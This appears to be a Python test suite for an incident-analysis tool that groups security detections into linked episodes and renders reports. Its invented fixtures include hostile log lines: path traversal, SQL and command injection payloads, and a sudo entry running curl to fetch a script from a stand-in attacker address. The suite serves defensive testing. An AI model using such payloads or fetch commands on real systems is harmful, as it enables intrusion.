"""Spec R5, R6, R7 (stage A3): one episode model. Every change and every detection is an episode E1..En (credentials
K1..Kn); a detection inside a change's window in the same source is part of that episode; one linker, through shared
entities other than the key entities; an episode another source confirms through a shared entity in time says so;
an unlinked high-severity episode is listed as not linked to the scenario, never baseline; the report is built on
the episodes at four levels (forest, timeline and episode table, episode cards, evidence) by one renderer.

Invented fixtures only (documentation addresses, example values)."""
import re
import unittest

KEY = "jdoe"
H = 3600
P0 = 1_790_000_000 - 1_790_000_000 % H
P1 = P0 + 14 * 24 * H - 1
ATTACKER, SCANNER, PROBER = "198.51.100.77", "198.51.100.200", "192.0.2.50"
PASSWORD = "Zq7mPw2xLk9"
WEB, VAULT, SHELL, IDS, MAIL, BACKUP = ("web · access", "vault · audit", "os · shell", "ids · alerts", "mail · smtp",
                                        "backup · jobs")
LONG = "a-very-long-index-name-for-a-source · and-an-even-longer-sourcetype-name-here"


def _finding(fid, rule, source, t0, t1, sev="medium", title=None, hits=(), **kw):
    idx, _, st = source.partition(" · ")
    f = {"id": fid, "rule": rule, "cat": rule.split(".")[0], "sev": sev, "title": title or rule, "criterion": rule,
         "source": source, "idx": idx, "st": st, "t0": t0, "t1": t1, "count": max(1, len(hits)), "hits": list(hits),
         "value": KEY, "detail": "", "related": [], "detections": []}
    f.update(kw)
    return f


def _change(fid, source, t0, t1, cat="new"):
    return _finding(fid, f"timeline.{cat}", source, t0, t1, title="New source" if cat == "new" else cat, cat=cat,
                    first_seen=[])


def _window(*values):
    vals = [{"typ": "ip", "value": v, "inn": 40, "out": 0, "out_hours": 0, "first": P0, "new": True, "driver": True}
            for v in values]
    return {"values": vals, "drivers": vals, "others": 0, "new": 0}


def case():
    """The story of test_story, in findings:
    - all period: a scanner probes the portal with path traversal (background: baseline);
    - day 1: one SQL injection from an address nothing else holds, high severity (not linked, never baseline);
    - day 2: a backup source never seen before holds jdoe, sharing nothing (before the chain: baseline);
    - day 6: a request carries jdoe's password in clear from ATTACKER (how it started);
    - day 9: the vault source, new, holds jdoe from ATTACKER; an IDS alert in another source names ATTACKER ten
      minutes later (it confirms the vault episode);
    - two hours later: the shell source, new, holds jdoe from ATTACKER, and a sudo command inside its window;
    - day 12: a mail source, new, sharing nothing (not linked)."""
    hits, findings = [], []

    def hit(t, host, raw):
        hits.append({"t": t, "host": host, "raw": raw, "run": "r1", "idx": "x", "st": "y"})
        return len(hits) - 1

    scan = [hit(P0 + h * H + 540, "portal-01", f'{SCANNER} - - [x] "GET /portal/..%2f..%2fetc%2fpasswd?user={KEY} '
                                                 f'HTTP/1.1" 200 512') for h in range(0, 14 * 24, 7)]
    findings.append(_finding("a1", "web.traversal", WEB, P0 + 540, P0 + 330 * H, title="Path traversal", hits=scan,
                             span=[P0 + 540, P0 + 330 * H]))
    t = P0 + 24 * H
    findings.append(_finding("a2", "web.sqli", WEB, t, t, sev="high", title="SQL injection",
                             hits=[hit(t, "portal-01", f'{PROBER} - - [x] "GET /portal/item?id=1%27%20OR%201=1-- '
                                                       f'HTTP/1.1" 200 512')]))
    findings.append(_change("c1", BACKUP, P0 + 50 * H, P0 + 51 * H))
    t = P0 + 150 * H + 1200
    findings.append(_finding("a3", "leak.secret", WEB, t, t, title="Credential in clear",
                             hits=[hit(t, "portal-01", f'{ATTACKER} - - [x] "GET /portal/login?user={KEY}&password='
                                                       f'{PASSWORD} HTTP/1.1" 200 512')]))
    findings.append(_change("c2", VAULT, P0 + 216 * H, P0 + 217 * H - 1))
    t = P0 + 216 * H + 600
    findings.append(_finding("a4", "ids.alert", IDS, t, t, title="IDS alert", signature="ET POLICY suspicious agent",
                             hits=[hit(t, "sensor-1", f'{{"alert": {{"signature": "ET POLICY suspicious agent", '
                                                      f'"category": "Misc"}}, "src_ip": "{ATTACKER}", '
                                                      f'"dest_ip": "203.0.113.5"}}')]))
    findings.append(_change("c3", SHELL, P0 + 218 * H, P0 + 219 * H - 1))
    t = P0 + 218 * H + 300
    findings.append(_finding("a5", "unix.sudo", SHELL, t, t, title="Sudo command",
                             hits=[hit(t, "app-02", f"sudo: {KEY} : TTY=pts/0 ; COMMAND=/usr/bin/curl -s "
                                                    f"http://{ATTACKER}/x0.sh")]))
    findings.append(_change("c4", MAIL, P0 + 290 * H, P0 + 291 * H - 1))
    findings.sort(key=lambda f: f["t0"])
    res = {"findings": findings, "hits": hits, "period": [P0, P1], "notes": [],
           "series": {s: [(P0, 1)] for s in (WEB, VAULT, SHELL, IDS, MAIL, BACKUP, "dns · query")},
           "pulled": [WEB, VAULT, SHELL, IDS, MAIL, BACKUP], "keys": [KEY],
           "windows": {"c1": _window("bk-01"), "c2": _window(ATTACKER), "c3": _window(ATTACKER),
                       "c4": _window("mx-01")}, "kinds": {},
           "logons": {"analysis": {"logons": 0, "totals": {}, "accounts": [], "sources": []}, "after": [],
                      "rows": [], "times": [], "src_hosts": []}}
    return res


def model_of(res):
    from voyager.analyzers import incident
    from voyager.analyzers.incident import episodes
    model = incident.build(res, {KEY})
    model["cred_seeds"] = []
    model["episodes"] = episodes.build(res, model, {KEY})
    return model


def ep_of(model, fid):
    """The episode holding finding fid (its own, or the change it sits in)."""
    return next(e for e in model["episodes"]["all"] if e["obj"]["f"]["id"] == fid
                or any(s["f"]["id"] == fid for s in e["inside"]))


class KeyedScenarioRankTest(unittest.TestCase):
    """A linked group no key entity is named in (its changes name another value) is never the most likely scenario
    over one the key entity takes part in, however strong its detections: it is context."""

    def test_a_group_the_key_entity_takes_part_in_is_the_scenario(self):
        res = case()
        other = "198.51.100.140"
        t = P0 + 100 * H
        hit = len(res["hits"])
        res["hits"].append({"t": t, "host": "build-03", "raw": f'{other} - - [x] "GET /cgi-bin/run?c=id;uname HTTP/1.1"'
                            f' 200 64', "run": "r1", "idx": "x", "st": "y"})
        res["findings"].append(_finding("u1", "web.cmd", WEB, t, t, sev="high", title="Command injection",
                                        hits=[hit], value=""))
        c = _change("u2", "build · ci", t + 600, t + H)
        c["value"] = "svc-batch"
        res["findings"].append(c)
        res["windows"]["u2"] = _window(other)
        res["findings"].sort(key=lambda f: f["t0"])
        groups = model_of(res)["episodes"]["groups"]
        self.assertGreater(len(groups), 1)
        scen = {s["f"]["id"] for e in groups[0] for s in [e["obj"]] + e["inside"]}
        self.assertIn("a3", scen)                           # the key entity's chain
        self.assertNotIn("u1", scen)
        self.assertTrue(any(e["keyed_by"] for e in groups[0]))


class EpisodeModelTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.res = case()
        cls.model = model_of(cls.res)
        cls.ep = cls.model["episodes"]

    def test_one_id_scheme_in_time_order(self):
        eps = self.ep["all"]
        self.assertEqual([e["n"] for e in eps], [f"E{i}" for i in range(1, len(eps) + 1)])
        self.assertEqual([e["t"] for e in eps], sorted(e["t"] for e in eps))
        for s in self.model["steps"] + self.model["context"]:            # every finding names its episode
            self.assertRegex(s["n"], r"^E\d+$")

    def test_a_detection_inside_a_change_window_is_part_of_it(self):
        shell = ep_of(self.model, "a5")
        self.assertEqual(shell["obj"]["f"]["id"], "c3")
        self.assertEqual([s["f"]["id"] for s in shell["inside"]], ["a5"])
        self.assertEqual(len(self.ep["all"]), 8)                             # 9 findings, the sudo one folded

    def test_the_old_host_and_time_linker_is_gone(self):
        self.assertNotIn("entry", self.model)
        for s in self.model["steps"]:
            self.assertNotIn("link", s)

    def test_links_go_through_shared_entities_only(self):
        for fid in ("c2", "c3"):
            e = ep_of(self.model, fid)
            self.assertIsNotNone(e["link"], e["n"])
            self.assertIn(("ip", ATTACKER), e["link"]["via"])
        leak = ep_of(self.model, "a3")
        self.assertIsNone(leak["link"])
        self.assertTrue(leak["led"])
        mail = ep_of(self.model, "c4")
        self.assertIsNone(mail["link"])
        self.assertFalse(mail["led"])

    def test_the_chain_starts_at_its_first_linked_episode(self):
        self.assertEqual(self.ep["start"]["obj"]["f"]["id"], "a3")
        self.assertEqual([e["obj"]["f"]["id"] for e in self.ep["chain"]], ["a3", "c2", "a4", "c3"])

    def test_an_unlinked_high_severity_episode_is_never_baseline(self):           # R5
        sqli = ep_of(self.model, "a2")
        self.assertIn(sqli, self.ep["unlinked"])
        self.assertNotIn(sqli, self.ep["baseline"])
        self.assertEqual(sqli["state"], "unlinked")

    def test_background_and_earlier_unrelated_changes_are_baseline(self):
        self.assertEqual({e["obj"]["f"]["id"] for e in self.ep["baseline"]}, {"a1", "c1"})
        self.assertIn(ep_of(self.model, "c4"), self.ep["unlinked"])

    def test_another_source_confirms_an_episode(self):                            # R5
        vault, ids = ep_of(self.model, "c2"), ep_of(self.model, "a4")
        self.assertIn((ids, ("ip", ATTACKER)), vault["corr"])
        self.assertIn((vault, ("ip", ATTACKER)), ids["corr"])
        shell = ep_of(self.model, "c3")                                    # two hours apart: not "in time"
        self.assertNotIn(vault, [o for o, _ in shell["corr"]])


class EpisodeReportTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        from voyager.analyzers import incident
        cls.res = case()
        cls.model = model_of(cls.res)
        cls.md = incident.markdown("Case", cls.res, cls.model)
        cls.html = incident.render_html("Case", cls.res, cls.model)
        cls.n = {fid: ep_of(cls.model, fid)["n"] for fid in ("a1", "a2", "a3", "a4", "a5", "c1", "c2", "c3", "c4")}

    @staticmethod
    def section(text, head, end="\n## "):
        i = text.index(head)
        j = text.find(end, i + len(head))
        return text[i:j if j >= 0 else len(text)]

    def test_one_id_scheme_in_the_report(self):                                   # R6
        for text in (self.md, self.html):
            self.assertIsNone(re.search(r"\b(?:[Ss]tep|[Ii]tem)s? \d|\bC\d+\b|#step-|#win-", text))
            self.assertIn(self.n["a3"], text)

    def test_the_four_levels_in_order(self):                                      # R7
        heads = re.findall(r"^## .*", self.md, re.M)
        self.assertEqual(heads[:3], ["## What happened", "## Timeline and episodes", "## Episodes"])
        for h in ("## Credentials found", "## Logons", "## Indicators", "## Recommended actions",
                  "## Scope and limits"):
            self.assertIn(h, heads)
        for gone in ("## Summary", "## Steps", "## Anomalous activity", "## Timeline\n"):
            self.assertNotIn(gone, self.md)

    def test_the_forest(self):
        wh = self.section(self.md, "## What happened")
        figs = next(ln for ln in wh.splitlines() if ln.startswith("**Key figures**"))
        for want in ("jdoe", "7 sources", "1 not pulled", "1 high-severity", "1 credential in clear"):
            self.assertIn(want, figs)
        sc = self.section(wh, "### Most likely scenario", "\n### ")
        lines = [ln for ln in sc.splitlines() if re.match(r"\d+\. ", ln)]
        self.assertEqual([re.search(r"\bE\d+\b", ln).group(0) for ln in lines],
                         [self.n[i] for i in ("a3", "c2", "a4", "c3")])
        self.assertIn(f"shown via {ATTACKER}", lines[1])
        self.assertIn(f"shares {ATTACKER} with {self.n['a4']} in {IDS}", lines[1])     # an entity and a time
        self.assertIn("K1", lines[0])                                       # the leak names its credential row
        self.assertNotIn(PASSWORD, wh)
        self.assertNotIn("COMMAND=", sc)                                    # no raw kinds at this level
        ans = self.section(wh, "### Answers", "\n### ")
        start = next(ln for ln in ans.splitlines() if "How it started" in ln)
        self.assertIn(self.n["a3"], start)
        nl = self.section(wh, "### Not linked to the scenario", "\n### ")
        self.assertIn(self.n["a2"], nl)
        self.assertIn("high", nl)
        self.assertIn(self.n["c4"], nl)
        base = self.section(wh, "<details><summary>Baseline", "</details>")
        self.assertIn(self.n["a1"], base)
        self.assertIn(self.n["c1"], base)
        self.assertNotIn(self.n["a2"], base)

    def test_no_chain_means_initial_access_not_established(self):
        from voyager.analyzers import incident
        res = case()
        res["windows"] = {k: _window("other-" + k) for k in res["windows"]}
        res["findings"] = [f for f in res["findings"] if f["id"] not in ("a3", "a4", "a5")]
        model = model_of(res)
        self.assertEqual(model["episodes"]["chain"], [])
        md = incident.markdown("Case", res, model)
        start = next(ln for ln in md.splitlines() if "How it started" in ln)
        self.assertIn("initial access not established", start)

    def test_the_episode_table_and_its_filters(self):
        for f in ("all", "chain", "drift", "detect", "unlinked", "base"):
            self.assertIn(f'data-filter="{f}"', self.html)
        row = re.search(rf'<tr class="([^"]*)" data-ep="{self.n["a2"]}"', self.html)
        self.assertIsNotNone(row)
        self.assertTrue({"unlinked", "detect"} <= set(row.group(1).split()), row.group(1))
        row = re.search(rf'<tr class="([^"]*)" data-ep="{self.n["c2"]}"', self.html)
        self.assertTrue({"chain", "drift"} <= set(row.group(1).split()), row.group(1))
        self.assertIn("| Episode |", self.section(self.md, "## Timeline and episodes"))

    def test_one_card_per_episode(self):                                           # level 3
        cards = self.section(self.md, "## Episodes")
        for fid, e in self.n.items():
            if fid != "a5":
                self.assertIn(f"### {e}:", cards)
        shell = self.section(cards, f"### {self.n['c3']}:", "\n### ")
        self.assertIn("Sudo command", shell)                                # the detection inside it
        self.assertIn("why it stood out", shell)
        self.assertIn('id="' + self.n["c3"] + '"', self.html)

    def test_evidence_cross_links_episodes(self):                                  # level 4
        self.assertIn("| Episodes |", self.section(self.md, "## Indicators"))
        self.assertIn('href="#' + self.n["c2"] + '"', self.html)
        self.assertIn(self.n["a3"], self.section(self.md, "## Credentials found"))

    def test_one_renderer_for_markdown_and_html(self):
        from voyager.analyzers.incident import doc
        self.assertTrue(callable(doc.to_markdown) and callable(doc.to_html))

    def test_the_export_scripts_never_write_markup_from_strings(self):
        for bad in ("inner" + "HTML", "outer" + "HTML", "insertAdjacent" + "HTML", "document." + "write"):
            self.assertNotIn(bad, self.html)
        self.assertIn("<script>", self.html)
        self.assertIn("@media print", self.html)

    def test_report_version(self):
        from voyager.analyzers import incident
        self.assertGreaterEqual(incident.REPORT_VERSION, 18)


class TimelineChartTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        from voyager.analyzers import incident
        from voyager.analyzers.incident import timechart
        cls.res = case()
        cls.res["series"][LONG] = [(P0, 3)]
        cls.res["findings"].append(_change("c9", LONG, P0 + 100 * H, P0 + 101 * H))
        cls.model = model_of(cls.res)
        cls.svg = timechart.html_block(cls.res, cls.model, incident.when)

    def test_lines_only_between_linked_episodes(self):
        self.assertEqual(len(re.findall(r'class="link"', self.svg)),
                         sum((1 if e["link"] else 0) + len(e["also"]) for e in self.model["episodes"]["all"]))

    def test_close_markers_do_not_overlap(self):
        pts = [(float(x), float(y)) for x, y in re.findall(r'<circle cx="([\d.]+)" cy="([\d.]+)"', self.svg)]
        self.assertTrue(pts)
        for i, a in enumerate(pts):
            for b in pts[i + 1:]:
                self.assertGreaterEqual(abs(a[0] - b[0]) + abs(a[1] - b[1]), 16, (a, b))

    def test_long_source_labels_are_cut_with_the_whole_name_kept(self):
        self.assertIn(f"<title>{LONG}</title>", self.svg)
        self.assertNotIn(f">{LONG}</text>", self.svg)

    def test_zoom_into_peaks(self):
        self.assertIn('class="tl-zoom"', self.svg)
        for e in self.model["episodes"]["all"]:
            if e["kind"] == "change":
                self.assertIn(f'<option value="{e["t"]},{e["t1"]}">{e["n"]}', self.svg)
        self.assertIn("data-t0=", self.svg)


class ReviewItemsTest(unittest.TestCase):
    """The external review of stage A3: the semantic prefilter, short investigations, logon steps folded into their
    change, a medium detection before the chain, and the families in the cards."""

    def test_the_prefilter_lets_vault_http_and_process_records_through(self):        # item 2
        from voyager.analyzers.anomalies import semantic
        for raw in ('time=1 op=read path=kv/app/db client=198.51.100.77',
                    '{"type": "response", "path": "secret/data/app", "client": "198.51.100.77"}',
                    '2026-01-01 10:00:00|198.51.100.77|GET|example.com|/x|403|512',
                    '{"responseCode": 500, "uri": "/x", "src": "198.51.100.77"}',
                    '1 2 198.51.100.77 TCP_DENIED/403 512 GET http://example.com/x - NONE/- -'):
            self.assertTrue(any(k in raw.lower() for k in semantic.KEYWORDS), raw)

    def test_an_investigation_of_hours_is_binned_in_minutes(self):                   # item 3
        from voyager.analyzers.anomalies import detect
        six_hours = {P0 + m * 60: 1 for m in range(6 * 60)}
        self.assertLess(detect._step_of(six_hours), H)
        two_days = {P0 + m * 600: 1 for m in range(2 * 24 * 6)}
        self.assertEqual(detect._step_of(two_days), H)
        self.assertEqual(sum(detect._rebin(six_hours, 900).values()), 6 * 60)

    def test_a_logon_step_folds_into_the_change_of_its_sourcetype(self):              # item 4
        res = case()
        t = P0 + 218 * H + 900
        res["findings"].append(_finding("l1", "auth.valid", "logons · shell, other", t, t, title="Logon",
                                        cat="logon", idx="", st="shell, other", accounts=[KEY]))
        res["findings"].sort(key=lambda f: f["t0"])
        model = model_of(res)
        self.assertEqual(ep_of(model, "l1")["obj"]["f"]["id"], "c3")

    def test_a_medium_detection_before_the_chain_is_not_baseline(self):              # item 5
        res = case()
        t = P0 + 30 * H
        res["findings"].append(_finding("a9", "web.xss", WEB, t, t, title="Cross-site scripting",
                                        hits=[]))
        res["findings"].sort(key=lambda f: f["t0"])
        model = model_of(res)
        e = ep_of(model, "a9")
        self.assertEqual(e["state"], "unlinked")
        self.assertNotIn(e, model["episodes"]["baseline"])

    def test_a_card_names_the_family_its_action_and_fields(self):                   # item 6
        from voyager.analyzers import incident
        res = case()
        res["kinds"] = {"c3": [{"sig": "sudo: <key> : TTY=<v> ; COMMAND=<v>", "n": 3, "first": P0 + 218 * H,
                                "last": P0 + 218 * H + 60, "t": P0 + 218 * H, "fam": "unix.sudo",
                                "action": "run as root", "role": "actor",
                                "fields": {"user": KEY, "command": "/usr/bin/id"},
                                "raw": f"sudo: {KEY} : TTY=pts/0 ; COMMAND=/usr/bin/id"}]}
        model = model_of(res)
        md = incident.markdown("Report", res, model)
        card = md[md.index(f"### {ep_of(model, 'c3')['n']}:"):]
        card = card[:card.index("\n### ")] if "\n### " in card else card
        self.assertIn("unix.sudo · run as root", card)
        self.assertIn("command=/usr/bin/id", card)
        self.assertIn("the key entity as actor", card)

    def test_daily_recurring_spikes_fold_to_baseline_and_attack_chain_wins(self):
        """Release 18.30 (Finding D): daily recurring timeline.spike episodes in one source fold into
        one baseline rhythm episode and NEVER hijack Most likely scenario or How it started from real
        attack detections (SQLi + command execution + IDS)."""
        res = case()
        # Inject 10 daily recurring spikes 24h apart in one source sharing an IP driver
        for day in range(1, 11):
            t = P0 + (day * 24 + 5) * H
            fid = f"sp{day}"
            res["findings"].append(_change(fid, "cron · job", t, t + H, cat="spike"))
            res["windows"][fid] = _window("192.0.2.99")
        res["findings"].sort(key=lambda f: f["t0"])
        model = model_of(res)
        ep = model["episodes"]
        # 1. All 10 daily spikes folded into ONE baseline episode, none in the attack chain!
        cron_eps = [e for e in ep["all"] if e["source"] == "cron · job"]
        self.assertEqual(len(cron_eps), 1)
        self.assertEqual(cron_eps[0]["state"], "base")
        self.assertEqual(cron_eps[0].get("recurring_count"), 10)
        # 2. Real attack chain (a3 -> c2 -> a4 -> c3) remains Most likely scenario and How it started!
        self.assertEqual(ep["start"]["obj"]["f"]["id"], "a3")
        self.assertEqual([e["obj"]["f"]["id"] for e in ep["groups"][0]], ["a3", "c2", "a4", "c3"])
        # 3. Every folded context finding carries the kept baseline episode's E# so markdown/actions never raise KeyError('n')
        from voyager.analyzers import incident
        for c in model["context"]:
            self.assertRegex(c["n"], r"^E\d+$")
        md = incident.markdown("Daily Spike Report", res, model)
        self.assertIn("## Recommended actions", md)

    def test_real_attack_chain_outranks_larger_drift_and_logon_group(self):
        """Release 18.34 (Bug #2): a real multi-phase attack chain (SQLi + command execution) the key entity takes
        part in opens Most likely scenario / How it started ahead of a larger drift+logon group."""
        res = {"period": [P0, P0 + 500 * H], "hits": [], "windows": {}, "kinds": {},
               "findings": [
                   # Smaller 2-episode real attack chain (SQLi + command injection sharing ATTACKER)
                   _finding("atk1", "web.sqli", WEB, P0 + 10 * H, P0 + 10 * H + 60,
                            title="SQL injection", sev="high", hosts=["app-09"], addresses=[ATTACKER],
                            accounts=[KEY]),
                   _finding("atk2", "web.cmd", WEB, P0 + 10 * H + 120, P0 + 10 * H + 180,
                            title="Command injection", sev="high", hosts=["app-09"], addresses=[ATTACKER]),
                   # Larger 5-episode drift + explicit-credential logon group sharing 192.0.2.88
                   _change("dr1", "dc · win", P0 + 250 * H, P0 + 251 * H, cat="new"),
                   _change("dr2", "dc · win", P0 + 260 * H, P0 + 261 * H, cat="spike"),
                   _change("dr3", "app · log", P0 + 270 * H, P0 + 271 * H, cat="new"),
                   _change("dr4", "app · log", P0 + 280 * H, P0 + 281 * H, cat="spike"),
                   _finding("lg1", "win.explicit", "dc · win", P0 + 285 * H, P0 + 285 * H + 60,
                            title="Explicit credential logon", sev="medium", hosts=["dc-01"],
                            addresses=["192.0.2.88"], accounts=["svc_dc"]),
               ]}
        for fid in ("dr1", "dr2", "dr3", "dr4"):
            res["windows"][fid] = _window("192.0.2.88")
        model = model_of(res)
        ep = model["episodes"]
        self.assertEqual(len(ep["groups"]), 2)
        self.assertEqual(ep["start"]["obj"]["f"]["id"], "atk1")
        self.assertEqual([e["obj"]["f"]["id"] for e in ep["groups"][0]], ["atk1", "atk2"])


WEB1, WEB2, DC = "web1 · access", "web2 · access", "dc · win"


def unrelated_case(linked=False):
    """The key entity's own evidence (its drift in the domain controller's source; a lockout then a successful logon
    and Kerberos failures, in the snapshot) and, a day earlier, a web chain in ONE sourcetype stored in two indexes
    (SQL injection, command injection, a credential in clear) that shares a portal host and an address only with
    itself. linked: the key entity's drift window holds the chain's address, minutes after it (positive control)."""
    t = P0 + 10 * H
    web = dict(hosts=["portal-07"], addresses=[ATTACKER], sev="high")
    findings = [_finding("w1", "web.sqli", WEB1, t, t + 60, title="SQL injection", **web),
                _finding("w2", "web.cmd", WEB2, t + 120, t + 180, title="Command injection", **web),
                _finding("w3", "leak.secret", WEB1, t + 240, t + 300, title="Credential in clear", **web),
                _change("k1", DC, t + 600 if linked else P0 + 40 * H, (t + 600 if linked else P0 + 40 * H) + H)]
    res = {"period": [P0, P1], "hits": [], "kinds": {}, "findings": findings, "keys": [KEY],
           "windows": {"k1": _window(ATTACKER if linked else "ws-07")}}
    snap = {"assessment": {"chains": {"anchor": KEY, "paths": [
                {"target": "portal-07", "likelihood": "independent"}]}},
            "logons": {"accounts": [{"account": KEY, "after_lock": True}]},
            "kerberos_analysis": {"findings": [{"accounts": [KEY], "title": "Pre-authentication failures",
                                                "severity": "medium", "rule": "kerb.preauth", "t0": P0 + 40 * H}]}}
    return res, snap


def keyed_case(keys, raw=None, **kw):
    """One high detection on web-01 (bob's, from 203.0.113.9), with one event when raw is given: whether
    episodes.build says a key entity takes part in it, and which keys."""
    from voyager.analyzers import incident
    from voyager.analyzers.incident import episodes
    t = P0 + 10 * H
    hits = [{"t": t, "host": "web-01", "raw": raw, "run": "r1", "idx": "x", "st": "y"}] if raw else []
    f = _finding("w1", "web.sqli", WEB1, t, t + 60, sev="high", hits=[0] if raw else [],
                 **{"accounts": ["bob"], "addresses": ["203.0.113.9"], "hosts": ["web-01"], **kw})
    res = {"period": [P0, P1], "hits": hits, "kinds": {}, "findings": [f], "keys": list(keys), "windows": {}}
    model = incident.build(res, set(keys))
    model["cred_seeds"] = []
    e = ep_of({"episodes": episodes.build(res, model, set(keys))}, "w1")
    return e["keyed"], e.get("keyed_by")


class PasswordWindowCredentialsTest(unittest.TestCase):
    """A change of a searched password's events is named by its label ("password of jdoe (K1)", as detect names it),
    never its value: the credential rows of that password inside its window are the window's, as any change's
    subject's are."""

    def test_a_password_change_window_holds_its_password_rows(self):
        from voyager.analyzers import incident
        from voyager.analyzers.incident import episodes
        label = f"password of {KEY} (K1)"
        t = P0 + 10 * H
        c = _change("p1", WEB, t, t + H)
        c["value"] = label
        raw = f'{ATTACKER} - - [x] "GET /portal/login?password={PASSWORD} HTTP/1.1" 200 512'
        d = _finding("d1", "leak.secret", WEB, t + 600, t + 600, title="Credential in clear", hits=[0], value="",
                     addresses=[ATTACKER])
        res = {"period": [P0, P1], "kinds": {}, "keys": [KEY], "findings": [c, d],
               "hits": [{"t": t + 600, "host": "portal-01", "raw": raw, "run": "r1", "idx": "web", "st": "access"}],
               "windows": {"p1": _window(ATTACKER)}}
        keys = {KEY, PASSWORD.lower()}
        model = incident.build(res, keys)
        model["cred_seeds"] = [PASSWORD]
        model["cred_labels"] = {PASSWORD.lower(): label}
        self.assertIn(PASSWORD, [r["value"] for r in model["creds"]])        # the event's row exists
        model["episodes"] = episodes.build(res, model, keys)
        e = ep_of(model, "p1")
        self.assertIn("d1", [s["f"]["id"] for s in e["inside"]])           # the detection is inside the window
        self.assertEqual([r["value"] for r in e["creds"]], [PASSWORD])


class KeyMatchTest(unittest.TestCase):
    """#119: a key entity takes part in an episode by its typed identity (an account's user, and its domain when both
    name one; an address; a host), in its fields or in the tokens of its events after the shared decoder; never by a
    substring."""

    def test_substrings_and_other_domains_are_not_the_key(self):
        for keys, raw, kw in ((["alice"], "GET /x?user=malice2 HTTP/1.1", {}),
                              (["192.0.2.1"], "src=192.0.2.10 GET /", {}),
                              (["alice@example.net"], "user=malice%40example.net", {}),
                              (["alice@example.net"], None, {"accounts": ["alice@example.com"]}),
                              (["CORP\\alice"], None, {"accounts": ["OTHER\\alice"]}),
                              # an encoded run is read whole, once decoded: never a token cut at its edge
                              (["alice@example.net"], "user=alice%40example.com", {}),
                              (["alice"], "user=alice%32", {}),
                              (["192.0.2.1"], "src=192.0.2.1%30 GET /", {}),
                              (["alice"], "x=1%2Balice%32", {}),
                              # every run the shared decoder reads (HTML entities too), and one a first decode makes
                              (["alice@example.net"], "user=alice&#64;example.com", {}),
                              (["alice@example.net"], "user=alice&commat;example.com", {}),
                              (["alice"], "user=alice&#50;", {}),
                              (["alice@example.net"], "user=alice%2540example.com", {})):
            with self.subTest(keys=keys, raw=raw, kw=kw):
                self.assertEqual(keyed_case(keys, raw, **kw), (False, []))

    def test_the_key_in_a_decoded_form_or_named_with_or_without_its_domain_is_the_key(self):
        import base64
        b64 = "base64:" + base64.b64encode(b"GET /login?user=alice&x=1 HTTP/1.1").decode("ascii")
        for keys, raw, kw in ((["alice"], "GET /x?user=%61lice HTTP/1.1", {}),
                              (["alice"], b64, {}),
                              (["alice@example.net"], "user=alice&#64;example.net", {}),
                              (["alice@example.net"], "user=alice%2540example.net", {}),
                              (["192.0.2.1"], "src=192.0.2.1:443 GET /", {}),
                              (["alice"], None, {"accounts": ["alice@example.net"]}),
                              (["alice@example.net"], None, {"accounts": ["Alice"]}),
                              (["CORP\\alice"], None, {"accounts": ["corp\\ALICE"]})):
            with self.subTest(keys=keys, raw=raw, kw=kw):
                self.assertEqual(keyed_case(keys, raw, **kw), (True, keys))


SPECIAL = 'Pa"ss% 2\\w=or d:x'                  # an invented password a token reader cannot read whole
LABEL = f"password of {KEY} (K1)"


def password_model(res, password=SPECIAL):
    """The model of res with the invented password a credential seed (key entity) named LABEL, as collect builds it."""
    from voyager.analyzers import incident
    from voyager.analyzers.incident import episodes
    keys = {KEY, password.lower()}
    model = incident.build(res, keys)
    model["cred_seeds"] = [password]
    model["cred_labels"] = {password.lower(): LABEL}
    model["episodes"] = episodes.build(res, model, keys)
    return model


class PasswordKeyTest(unittest.TestCase):
    """A leaked password is a key entity (it is auto-expanded as a credential seed): a change of its own events (detect
    names it by its label, never its value) and a detection carrying it take part in it, whatever characters it holds,
    and are named by its label, never the password."""

    def test_a_change_of_a_password_seed_is_keyed_by_its_label(self):
        t = P0 + 10 * H
        c = _change("p1", "build · ci", t, t + H)
        c["value"] = LABEL
        res = {"period": [P0, P1], "hits": [], "kinds": {}, "findings": [c], "keys": [KEY],
               "windows": {"p1": _window("198.51.100.140")}}
        self.assertEqual(ep_of(password_model(res), "p1")["keyed_by"], [LABEL])

    def test_a_detection_carrying_the_password_is_keyed_by_its_label_never_its_value(self):
        from voyager.analyzers.incident import episodes
        km = episodes.KeyEntities([KEY, SPECIAL.lower()], {SPECIAL.lower(): LABEL})
        e = {"kind": "detection", "inside": [], "creds": [{"value": SPECIAL, "n": "K1"}],
             "obj": {"f": {"accounts": [], "addresses": []}, "hits": []}}
        self.assertEqual({km.shown(k) for k in episodes._keyed(e, km, [])}, {LABEL})
        t = P0 + 10 * H                                     # a plain password read from the event's text
        raw = f"GET /login?user=svc&password={PASSWORD} HTTP/1.1"
        f = _finding("w1", "web.sqli", WEB1, t, t + 60, sev="high", hits=[0], value="", hosts=["web-01"])
        res = {"period": [P0, P1], "hits": [{"t": t, "host": "web-01", "raw": raw, "run": "r1", "idx": "x",
                                              "st": "y"}], "kinds": {}, "findings": [f], "keys": [KEY], "windows": {}}
        by = ep_of(password_model(res, PASSWORD), "w1")["keyed_by"]
        self.assertEqual(by, [LABEL])

    def test_a_chain_holding_the_password_says_so_not_independent(self):
        from voyager.analyzers.incident.workspace.narrative import what_happened_narrative
        res, snap = unrelated_case()
        t = P0 + 10 * H + 600
        c = _change("p1", "build · ci", t, t + H)
        c["value"] = LABEL
        res["findings"].append(c)
        res["findings"].sort(key=lambda f: f["t0"])
        res["windows"]["p1"] = _window(ATTACKER)
        model = password_model(res)
        self.assertIn("w1", {s["f"]["id"] for e in model["episodes"]["groups"][0] for s in [e["obj"]] + e["inside"]})
        story = what_happened_narrative(res, model, snap, model["episodes"])
        self.assertIn(f"in which {LABEL} takes part", story)
        self.assertNotIn("appears independent", story)
        self.assertNotIn(SPECIAL, story)


class ScenarioCalibrationTest(unittest.TestCase):
    """Stage F: the most likely scenario answers how the KEY ENTITY was compromised. A chain independent of every key
    entity is never the scenario; repeats of one sourcetype are not confirmation."""

    @classmethod
    def setUpClass(cls):
        from voyager.analyzers import incident
        from voyager.analyzers.incident.workspace.narrative import what_happened_narrative
        cls.res, snap = unrelated_case()
        cls.model = model_of(cls.res)
        cls.ep = cls.model["episodes"]
        cls.story = what_happened_narrative(cls.res, cls.model, snap, cls.ep)
        cls.res["what_happened"] = cls.story
        cls.md = incident.markdown("Case", cls.res, cls.model)
        cls.n = {fid: ep_of(cls.model, fid)["n"] for fid in ("w1", "w2", "w3", "k1")}

